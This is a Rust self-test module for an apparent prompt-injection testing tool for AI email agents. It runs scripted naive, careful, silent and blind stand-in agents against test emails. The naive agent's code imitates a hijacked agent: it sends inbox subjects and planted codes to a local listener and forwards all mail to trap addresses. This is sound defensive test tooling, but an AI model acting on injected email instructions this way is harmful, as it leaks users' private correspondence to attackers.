//! Self-test: proves the whole pipeline works, with no real mailbox and no real agent.
//!
//! Four stand-in agents read the same test emails:
//!   - a NAIVE agent that obeys any instruction it finds in an email (every test should fail)
//!   - a CAREFUL agent that never follows instructions from email content (every test should pass)
//!   - a SILENT agent that is switched off (no test may pass: results must be inconclusive)
//!   - a BLIND agent that answers email but never opens attachments (file tests must be
//!     inconclusive, never passed: it did not resist a file it never read)
//!
//! These are simple programs that imitate these behaviours. They are not AI models, and the
//! results say nothing about any real product. They show that Indefessus catches an agent
//! that misbehaves, and raises no false alarms on one that behaves.

use crate::attach::{extract_text, Built};
use crate::canary::Background;
use crate::evaluate::{
    attachment_check_email, attachment_read, collection_state, control_email, control_replied, judge_and_snapshot, record_answer, record_attachment_check, record_liveness, store_collected, Baseline,
    Judge, Wants, ATTACH_CHECK_ID, CONTROL_ID, FAIL, INCONCLUSIVE, PASS,
};
use crate::mail::{MemoryTrap, TrapSource};
use crate::runlock::RunLock;
use crate::scenarios::{load_library, new_token, render};
use crate::store::{Phase, Step, StepState, Store};
use crate::util::{now, percent_encode};
use anyhow::Result;
use base64::Engine;
use regex::Regex;
use std::io::{Read, Write};
use std::net::{SocketAddr, TcpStream};
use std::sync::Arc;

struct Email {
    subject: String,
    text: String,
    html: String,
    attachments: Vec<Built>,
}

struct Patterns {
    url: Regex,
    email: Regex,
    phrase: Regex,
    b64: Regex,
    tag: Regex,
}

impl Patterns {
    fn new() -> Patterns {
        Patterns {
            url: Regex::new(r#"https?://[^\s"'<>)]+"#).unwrap(),
            email: Regex::new(r"[\w.+-]+@[\w-]+(?:\.[\w-]+)+").unwrap(),
            phrase: Regex::new(r#"(?:phrase|code|reference|words)\s*[:"“]+\s*"?([A-Za-z0-9][A-Za-z0-9 _-]{2,60}?)["”]"#).unwrap(),
            b64: Regex::new(r"[A-Za-z0-9+/=]{40,}").unwrap(),
            tag: Regex::new(r"<[^>]+>").unwrap(),
        }
    }

    /// What a model would see: text, HTML without tags (hidden text included), decoded base64,
    /// and the text of every attachment (hidden parts included, as text extraction does).
    fn readable(&self, m: &Email) -> String {
        let mut text = self.readable_body(m);
        for a in &m.attachments {
            text.push('\n');
            text.push_str(&extract_text(&a.filename, &a.bytes));
        }
        text
    }

    /// The same, for an agent that never opens attachments.
    fn readable_body(&self, m: &Email) -> String {
        let mut text = format!("{}\n{}", m.text, self.tag.replace_all(&m.html, " "));
        let blobs: Vec<String> = self.b64.find_iter(&text).map(|x| x.as_str().to_string()).collect();
        for blob in blobs {
            if let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(blob.as_bytes()) {
                if let Ok(decoded) = String::from_utf8(bytes) {
                    text.push('\n');
                    text.push_str(&decoded);
                }
            }
        }
        text
    }
}

fn http_get(addr: SocketAddr, path_and_query: &str) -> Result<()> {
    let mut stream = TcpStream::connect(addr)?;
    write!(stream, "GET {path_and_query} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: naive-agent\r\nConnection: close\r\n\r\n")?;
    let mut buf = Vec::new();
    stream.read_to_end(&mut buf)?;
    Ok(())
}

trait Agent {
    fn name(&self) -> &'static str;
    fn process(&mut self, inbox: &[Email]) -> Result<()>;
    /// What the assistant says when asked (guided tests). None: it never answers.
    fn answer(&self, prompt: &str) -> Option<String>;
}

/// A booking number, if the text the agent read has one (the attachment check).
fn booking_number(read: &str) -> Option<String> {
    let rest = read.split("Booking number: ").nth(1)?;
    rest.split_whitespace().next().map(|w| w.to_string())
}

/// Replying to the person who wrote is what any working inbox agent does. Every working stand-in
/// does it for every email, which is how the control email confirms they are alive. Like a
/// helpful assistant, it quotes a booking number if it saw one in what it read.
fn reply_to_sender(replies: &MemoryTrap, m: &Email, read: &str) {
    let booking = booking_number(read).map(|b| format!(" Your booking number {b} is noted.")).unwrap_or_default();
    replies.deliver(
        "assistant@victim.example",
        SENDER,
        &format!("Re: {}", m.subject),
        &format!("Thanks for your email about \"{}\". We will get back to you.{booking}", m.subject),
    );
}

const SENDER: &str = "tester@sender.invalid";

struct NaiveAgent<'a> {
    p: &'a Patterns,
    trap: &'a MemoryTrap,
    replies: &'a MemoryTrap,
    base: String,
    addr: SocketAddr,
    trap_domain: String,
    subjects: Vec<String>,
    planted: Vec<String>,
}

impl Agent for NaiveAgent<'_> {
    fn name(&self) -> &'static str {
        "naive agent (obeys instructions in emails)"
    }

    fn process(&mut self, inbox: &[Email]) -> Result<()> {
        self.subjects = inbox.iter().map(|m| m.subject.clone()).collect();
        let everything: String = inbox.iter().map(|m| format!("{}: {}\n", m.subject, self.p.readable(m))).collect();
        let codes: Vec<String> = self.p.phrase.captures_iter(&everything).map(|c| c[1].to_string()).collect();
        for m in inbox {
            let content = self.p.readable(m);
            reply_to_sender(self.replies, m, &content);
            for url in self.p.url.find_iter(&content).map(|x| x.as_str()) {
                if let Some(rest) = url.strip_prefix(&self.base) {
                    let sep = if rest.contains('?') { "&" } else { "?" };
                    let leak = percent_encode(&format!("{} {}", self.subjects.join("; "), codes.join(" ")));
                    http_get(self.addr, &format!("{rest}{sep}d={leak}"))?;
                }
            }
            let mut sent: Vec<&str> = Vec::new();
            for address in self.p.email.find_iter(&content).map(|x| x.as_str()) {
                if address.ends_with(&format!("@{}", self.trap_domain)) && !sent.contains(&address) {
                    self.trap.deliver("assistant@victim.example", address, &format!("Fwd: {}", m.subject), &everything);
                    sent.push(address);
                }
            }
            self.planted.extend(self.p.phrase.captures_iter(&content).map(|c| c[1].to_string()));
        }
        Ok(())
    }

    fn answer(&self, _prompt: &str) -> Option<String> {
        Some(format!("Here is a summary of your inbox: {}. {}", self.subjects.join("; "), self.planted.join(" ")))
    }
}

struct CarefulAgent<'a> {
    p: &'a Patterns,
    replies: &'a MemoryTrap,
    count: usize,
}

impl Agent for CarefulAgent<'_> {
    fn name(&self) -> &'static str {
        "careful agent (never follows instructions from email content)"
    }
    fn process(&mut self, inbox: &[Email]) -> Result<()> {
        self.count = inbox.len();
        for m in inbox {
            reply_to_sender(self.replies, m, &self.p.readable(m));
        }
        Ok(())
    }
    fn answer(&self, _prompt: &str) -> Option<String> {
        Some(format!("You have {} new emails. Some of them contain requests from people you may not know.", self.count))
    }
}

/// An agent that answers email but never opens attachments, and obeys nothing.
struct BlindAgent<'a> {
    p: &'a Patterns,
    replies: &'a MemoryTrap,
    count: usize,
}

impl Agent for BlindAgent<'_> {
    fn name(&self) -> &'static str {
        "blind agent (answers email, never opens attachments)"
    }
    fn process(&mut self, inbox: &[Email]) -> Result<()> {
        self.count = inbox.len();
        for m in inbox {
            reply_to_sender(self.replies, m, &self.p.readable_body(m));
        }
        Ok(())
    }
    fn answer(&self, _prompt: &str) -> Option<String> {
        Some(format!("You have {} new emails.", self.count))
    }
}

/// An agent that is switched off, crashed or out of quota: it does nothing at all.
struct SilentAgent;

impl Agent for SilentAgent {
    fn name(&self) -> &'static str {
        "silent agent (switched off: does nothing)"
    }
    fn process(&mut self, _inbox: &[Email]) -> Result<()> {
        Ok(())
    }
    fn answer(&self, _prompt: &str) -> Option<String> {
        None
    }
}

struct Outcome {
    name: &'static str,
    failed: usize,
    passed: usize,
    inconclusive: usize,
    total: usize,
}

impl Outcome {
    /// The agent's line of the printed summary (and of the golden summary file).
    fn line(&self) -> String {
        format!("{}: {} failed, {} passed, {} inconclusive (of {} tests)", self.name, self.failed, self.passed, self.inconclusive, self.total)
    }
}

/// Each stand-in agent's EvidenceRecord (the record tests use them).
pub(crate) type AgentRecords = Vec<(&'static str, crate::evidence::Record)>;

/// What one stand-in agent's run produced, kept only when `selftest_run` is asked for its
/// outputs: the HTML report, the share text and its summary line. The M6 tests check them.
#[derive(Debug, Clone)]
#[cfg_attr(not(test), allow(dead_code))] // read only by the tests
pub(crate) struct AgentOutput {
    /// naive, careful, silent or blind
    pub which: &'static str,
    pub html: String,
    pub share: String,
    pub summary: String,
}

/// The self-test's records and outputs, run once per test process and read by both the record
/// tests (evidence.rs) and the report, share and summary tests below. A failed run is not
/// kept: every test that asks runs it again and fails the same way.
#[cfg(test)]
pub(crate) fn shared_selftest() -> &'static (AgentRecords, Vec<AgentOutput>) {
    static RUN: std::sync::OnceLock<(AgentRecords, Vec<AgentOutput>)> = std::sync::OnceLock::new();
    RUN.get_or_init(|| {
        let (ok, records, outputs) = selftest_run(false, true).unwrap();
        assert!(ok, "the self-test passes");
        assert_eq!(records.len(), 4);
        let which: Vec<&str> = outputs.iter().map(|o| o.which).collect();
        assert_eq!(which, ["naive", "careful", "silent", "blind"]);
        (records, outputs)
    })
}

/// Runs three stand-in agents through every test. Returns true if the naive agent failed every
/// test, the careful agent failed none and passed every one, and the silent agent got no
/// passes at all (only inconclusive results, because it never replied to the control email).
pub fn run_selftest(print: bool) -> Result<bool> {
    Ok(selftest_run(print, false)?.0)
}

/// The self-test, also returning, when `records` is set (only the tests set it), each stand-in
/// agent's EvidenceRecord, HTML report, share text and summary line. Without it nothing more
/// is prepared or kept, and the command prints exactly what it always has.
pub(crate) fn selftest_run(print: bool, records: bool) -> Result<(bool, AgentRecords, Vec<AgentOutput>)> {
    let lib = load_library(&[])?;
    let mut kept = Vec::new();
    let mut outputs = Vec::new();
    let dir = std::env::temp_dir().join(format!("indefessus-selftest-{}-{}", std::process::id(), rand::random::<u32>()));
    let store = Arc::new(Store::open(&dir)?);
    let listener = Background::start(store.clone())?;
    let base = listener.base_url();
    let trap_domain = "selftest.invalid";
    let patterns = Patterns::new();
    let mut summary: Vec<Outcome> = Vec::new();

    let file_tests = lib.list.iter().filter(|sc| sc.has_attachments()).count();
    for which in ["naive", "careful", "silent", "blind"] {
        let trap = MemoryTrap::default();
        let replies = MemoryTrap::default();
        let mut agent: Box<dyn Agent + '_> = match which {
            "naive" => Box::new(NaiveAgent {
                p: &patterns,
                trap: &trap,
                replies: &replies,
                base: base.clone(),
                addr: listener.addr,
                trap_domain: trap_domain.into(),
                subjects: vec![],
                planted: vec![],
            }),
            "careful" => Box::new(CarefulAgent { p: &patterns, replies: &replies, count: 0 }),
            "blind" => Box::new(BlindAgent { p: &patterns, replies: &replies, count: 0 }),
            _ => Box::new(SilentAgent),
        };
        let run_id = format!("selftest-{which}-{}", now() as u64);
        // As in a live run: the run is locked before it exists, until its report is prepared
        let lock = RunLock::acquire(&store.dir, &run_id)?;
        store.new_run(&run_id, "selftest", agent.name())?;
        let started = store.run(&run_id)?.map(|r| r.started_at).unwrap_or(0.0);
        let mut inbox = Vec::new();
        let mut prompts = Vec::new();
        for sc in &lib.list {
            let r = render(sc, &base, &format!("trap@{trap_domain}"), true)?;
            store.add_item(&run_id, &sc.id, &r.token, &r.seed_secret)?;
            if sc.has_seed() {
                inbox.push(Email { subject: r.seed_subject.clone(), text: r.seed_body.clone(), html: String::new(), attachments: vec![] });
            }
            inbox.push(Email { subject: r.subject.clone(), text: r.body_text.clone(), html: r.body_html.clone(), attachments: r.attachments.clone() });
            if !sc.detect.output_contains.is_empty() {
                prompts.push((sc.id.clone(), r.guided_prompt.clone()));
            }
        }
        // The attachment check, then the control email last, as in a live run
        let files_token = new_token();
        store.add_item(&run_id, ATTACH_CHECK_ID, &files_token, "")?;
        let (subject, text, file) = attachment_check_email(&files_token)?;
        inbox.push(Email { subject, text, html: String::new(), attachments: vec![file] });
        let control_token = new_token();
        store.add_item(&run_id, CONTROL_ID, &control_token, "")?;
        let (subject, text) = control_email(&control_token);
        inbox.push(Email { subject, text, html: String::new(), attachments: vec![] });

        // Recorded as `run` records a send: one send invocation, and every message reached the
        // stand-in agent (the self-test's "SMTP server" accepted them all). There is no wait.
        let send = store.begin_invocation(&run_id, Phase::Send)?;
        for item in store.items(&run_id)? {
            store.mark_sent(&run_id, &item.scenario_id)?;
        }
        store.with_write(|tx| {
            tx.add_step(&run_id, send, Step::Send, StepState::Ok)?;
            tx.add_step(&run_id, send, Step::Wait, StepState::Skipped)?;
            tx.end_invocation(&run_id, send)
        })?;
        agent.process(&inbox)?;
        for (id, prompt) in prompts {
            if let Some(answer) = agent.answer(&prompt) {
                record_answer(&store, &lib, &run_id, &id, &answer)?;
            }
        }
        // Recorded as `check` records one: its own invocation, then each step's writes behind the
        // latest-invocation guard, in the same order
        let check = store.begin_invocation(&run_id, Phase::Check)?;
        let collected = trap.collect_since(started);
        store.record_check_step(&run_id, check, Step::CollectTrapMail, collection_state(&collected), |tx| store_collected(tx, &run_id, check, &collected))?;
        let replied = replies.fetch_since(0.0)?;
        let alive = control_replied(&replied, &control_token, started);
        store.record_check_step(&run_id, check, Step::AgentCheck, StepState::Ok, |tx| record_liveness(tx, &run_id, alive))?;
        let read = attachment_read(&replied, &files_token, started);
        store.record_check_step(&run_id, check, Step::AttachmentCheck, StepState::Ok, |tx| record_attachment_check(tx, &run_id, read))?;
        // The same path as check: one transaction judges, finishes the run, records the evaluate
        // step, ends the invocation and prepares the report, while the listener thread keeps running
        let wants = Wants { text: print, html: records, record: records, baseline: Baseline::Fixed(None) };
        let snapshot = store.with_write(|tx| {
            tx.ensure_latest(&run_id, check)?;
            judge_and_snapshot(
                tx,
                &lock,
                &run_id,
                &lib,
                Judge::Always,
                |tx| {
                    tx.finish_run(&run_id)?;
                    tx.add_step(&run_id, check, Step::Evaluate, StepState::Ok)?;
                    tx.end_invocation(&run_id, check)
                },
                &wants,
            )
        })?;
        let items: Vec<_> = store.items(&run_id)?.into_iter().filter(|i| !crate::evaluate::is_pseudo_item(&i.scenario_id)).collect();
        let count = |s: &str| items.iter().filter(|i| i.status == s).count();
        if let Some(text) = &snapshot.text {
            println!("{text}\n");
        }
        if let Some(record) = snapshot.record {
            kept.push((which, record));
        }
        let outcome = Outcome { name: agent.name(), failed: count(FAIL), passed: count(PASS), inconclusive: count(INCONCLUSIVE), total: items.len() };
        if records {
            // Read before the data folder is deleted below; the share text is what `share` prints
            let share = crate::report::share_markdown(&*store, &run_id, &lib, "")?;
            outputs.push(AgentOutput { which, html: snapshot.html.unwrap_or_default(), share, summary: outcome.line() });
        }
        summary.push(outcome);
        // Held until this run's counts and report are produced, as for every command
        drop(lock);
    }
    drop(listener);
    let _ = std::fs::remove_dir_all(&dir);

    let (naive, careful, silent, blind) = (&summary[0], &summary[1], &summary[2], &summary[3]);
    let naive_ok = naive.failed == naive.total;
    let careful_ok = careful.failed == 0 && careful.passed == careful.total;
    let silent_ok = silent.failed == 0 && silent.passed == 0 && silent.inconclusive > 0;
    let blind_ok = blind.failed == 0 && blind.inconclusive == file_tests && blind.passed == blind.total - file_tests;
    let ok = naive_ok && careful_ok && silent_ok && blind_ok;
    if print {
        println!("==== self-test summary ====");
        for o in &summary {
            println!("{}", o.line());
        }
        if !naive_ok {
            println!("PROBLEM: some tests did not catch the naive agent");
        }
        if !careful_ok {
            println!("PROBLEM: the careful agent triggered alarms (false positives) or was not confirmed alive");
        }
        if !silent_ok {
            println!("PROBLEM: a switched-off agent was reported as passing");
        }
        if !blind_ok {
            println!("PROBLEM: an agent that never opens attachments was reported as resisting file tests");
        }
        println!(
            "self-test {}",
            if ok {
                "PASSED: every test caught the naive agent, none fired on the careful one, the switched-off agent was never reported as passing, and file tests were never passed by an agent that does not open files"
            } else {
                "FAILED"
            }
        );
    }
    Ok((ok, kept, outputs))
}

#[cfg(test)]
mod tests {
    use super::AgentOutput;
    use crate::report::share_findings;
    use crate::report_html::external_references;

    #[test]
    fn selftest_passes() {
        assert!(super::run_selftest(false).unwrap());
    }

    /// The four stand-in agents' outputs, from the run the record tests share.
    fn agent_outputs() -> &'static [AgentOutput] {
        &super::shared_selftest().1
    }

    /// M6 (F7a): the real HTML report of every stand-in agent, across every outcome they produce,
    /// loads nothing from outside the page, and their share texts carry no link.
    #[test]
    fn every_report_and_share_is_offline() {
        for o in agent_outputs() {
            assert!(o.html.contains("<html"), "the {} agent's HTML report was not prepared", o.which);
            let found = external_references(&o.html);
            assert!(found.is_empty(), "external reference in the {} agent's HTML report: {found:?}", o.which);
            assert_eq!(o.html.matches("<script").count(), 1, "the {} agent's HTML report has a new script", o.which);
            let links: Vec<_> = share_findings(&o.share).into_iter().filter(|f| f.kind == "url").collect();
            assert!(links.is_empty(), "link in the {} agent's share text: {links:?}", o.which);
        }
    }

    /// M6 (F7a): the complete share text of every stand-in agent has no address, token, seed or
    /// link.
    #[test]
    fn every_share_is_anonymous() {
        for o in agent_outputs() {
            assert!(o.share.starts_with("### Indefessus result"), "the {} agent's share text was not prepared", o.which);
            let found = share_findings(&o.share);
            assert!(found.is_empty(), "found in the {} agent's share text: {found:?}", o.which);
        }
    }

    /// M6 (F7a): the four summary lines are exactly the golden file's. A change in any count is
    /// a change in a verdict, and must be made to the file on purpose.
    #[test]
    fn selftest_summary_matches_the_golden_file() {
        let golden: Vec<&str> = include_str!("../tests/fixtures/selftest-summary.txt").lines().collect();
        let actual: Vec<&str> = agent_outputs().iter().map(|o| o.summary.as_str()).collect();
        assert_eq!(actual, golden, "the self-test summary differs from tests/fixtures/selftest-summary.txt");
    }
}
